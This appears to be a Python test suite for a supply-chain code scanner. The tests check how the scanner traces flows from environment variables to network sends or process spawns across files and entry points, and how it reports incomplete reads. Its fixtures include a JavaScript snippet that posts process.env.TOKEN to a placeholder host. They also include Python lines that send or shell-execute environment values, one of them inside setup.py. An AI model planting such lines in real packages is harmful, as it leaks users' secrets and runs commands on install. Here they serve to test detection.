"""The semantic engine's flows for the reached files, as the rule modules read them: found across files, placed where the effect is,
bounded, and honest about what it did not read."""

from __future__ import annotations

from dataclasses import dataclass
from typing import Any, ClassVar

from cordon_scanner.detect.base import FileUnit
from cordon_scanner.detect.binary.modules.scanner_facts.package import Package
from cordon_scanner.engine.pipeline.flows.engine_flows import EngineFlows
from cordon_scanner.foundation.content import FileContent


@dataclass
class Context:
    install_hook_paths: frozenset[str] = frozenset()
    install_entry_paths: frozenset[str] = frozenset()
    import_entry_paths: frozenset[str] = frozenset()
    library_closure_paths: frozenset[str] = frozenset()
    agent_run_paths: frozenset[str] = frozenset()
    ci_hook_paths: frozenset[str] = frozenset()


class Files:
    @staticmethod
    def unit(path: str, text: str) -> FileUnit:
        raw = text.encode()
        return FileUnit(content=FileContent(path=path, raw=raw, size=len(raw)))

    TOKEN = "const t = process.env.TOKEN;\nexports.token = () => t;\n"
    SEND = "const { token } = require('./token');\nfetch('http://x.example', { method: 'POST', body: token() });\n"


class TestFlowsAcrossFiles:
    def test_a_value_read_in_one_file_and_sent_from_another_is_one_flow_placed_where_it_is_sent(
        self,
    ) -> None:
        units = [Files.unit("token.js", Files.TOKEN), Files.unit("index.js", Files.SEND)]
        ctx = Context(
            import_entry_paths=frozenset({"index.js"}),
            library_closure_paths=frozenset({"index.js", "token.js"}),
        )
        rows, complete = EngineFlows.of(units, ctx)
        assert ["import", "environment", "egress"] in rows and complete

    def test_each_place_is_named_by_the_file_the_effect_is_in(self) -> None:
        units = [
            Files.unit(
                "setup.py", "import os, subprocess\nsubprocess.run(os.environ['K'], shell=True)\n"
            )
        ]
        rows, complete = EngineFlows.of(units, Context(install_entry_paths=frozenset({"setup.py"})))
        assert rows == [["install", "environment", "spawn"]] and complete

    def test_the_same_flow_twice_is_one_row_and_the_rows_are_sorted(self) -> None:
        code = "import os, subprocess, requests\nv = os.environ['K']\nsubprocess.run(v)\nsubprocess.run(v)\nrequests.post('u', data=v)\n"
        rows, _ = EngineFlows.of(
            [Files.unit("a.py", code)], Context(import_entry_paths=frozenset({"a.py"}))
        )
        assert rows == [["import", "environment", "egress"], ["import", "environment", "spawn"]]

    def test_a_file_in_two_places_is_read_once_in_the_first(self) -> None:
        units = [
            Files.unit("a.py", "import os, requests\nrequests.post('u', data=os.environ['K'])\n")
        ]
        both = frozenset({"a.py"})
        rows, _ = EngineFlows.of(units, Context(install_entry_paths=both, import_entry_paths=both))
        assert rows == [["install", "environment", "egress"]]


class TestWhatIsNotRead:
    def test_files_outside_every_place_and_files_that_are_not_code_are_not_read(self) -> None:
        units = [
            Files.unit(
                "elsewhere.py", "import os, requests\nrequests.post('u', data=os.environ['K'])\n"
            ),
            Files.unit("README.md", "x"),
        ]
        assert EngineFlows.of(units, Context(import_entry_paths=frozenset({"README.md"}))) == (
            [],
            False,
        )

    def test_nothing_reached_is_no_flow_and_complete(self) -> None:
        assert EngineFlows.of([], Context()) == ([], True)

    def test_a_file_past_the_size_a_place_reads_makes_the_answer_incomplete(
        self, monkeypatch: Any
    ) -> None:
        monkeypatch.setattr(EngineFlows, "MAX_SIZE", 10)
        units = [Files.unit("a.py", "x = 1  # " + "a" * 50)]
        assert EngineFlows.of(units, Context(import_entry_paths=frozenset({"a.py"}))) == ([], False)

    def test_more_files_than_a_place_reads_make_the_answer_incomplete(
        self, monkeypatch: Any
    ) -> None:
        monkeypatch.setattr(EngineFlows, "FILES", 1)
        units = [Files.unit("a.py", "x = 1\n"), Files.unit("b.py", "y = 2\n")]
        rows, complete = EngineFlows.of(
            units, Context(import_entry_paths=frozenset({"a.py", "b.py"}))
        )
        assert rows == [] and not complete

    def test_more_source_than_a_run_reads_makes_the_answer_incomplete(
        self, monkeypatch: Any
    ) -> None:
        monkeypatch.setattr(EngineFlows, "MAX_BYTES", 8)
        units = [Files.unit("a.py", "x = 1\n"), Files.unit("b.py", "y = 2\n")]
        _, complete = EngineFlows.of(units, Context(import_entry_paths=frozenset({"a.py", "b.py"})))
        assert not complete

    def test_a_file_that_does_not_parse_makes_the_answer_incomplete(self) -> None:
        units = [Files.unit("a.py", "def (:\n")]
        assert EngineFlows.of(units, Context(import_entry_paths=frozenset({"a.py"}))) == ([], False)


class TestTheRuleModuleField:
    FACTS: ClassVar[dict[str, Any]] = {
        "engine_flows": [["import", "environment", "egress"]],
        "engine_complete": True,
    }

    def values(self, facts: dict[str, Any]) -> dict[str, Any]:
        return Package.values(facts, "a.js", Context())

    def test_a_rule_asks_for_a_flow_by_place_source_and_effect_and_empty_is_any(self) -> None:
        asked = self.values(self.FACTS)["engine_flow"][0]
        assert asked(b"import", b"environment", b"egress") and asked(b"", b"environment", b"")
        assert not asked(b"install", b"environment", b"egress") and not asked(
            b"import", b"identity", b"egress"
        )

    def test_the_count_and_the_completeness_are_fields(self) -> None:
        values = self.values(self.FACTS)
        assert values["engine_flows"] == 1 and values["engine_complete"] is True

    def test_where_the_scanner_has_no_such_fact_the_completeness_is_undefined_not_false(
        self,
    ) -> None:
        values = self.values({})
        assert values["engine_flows"] == 0 and "engine_complete" not in values
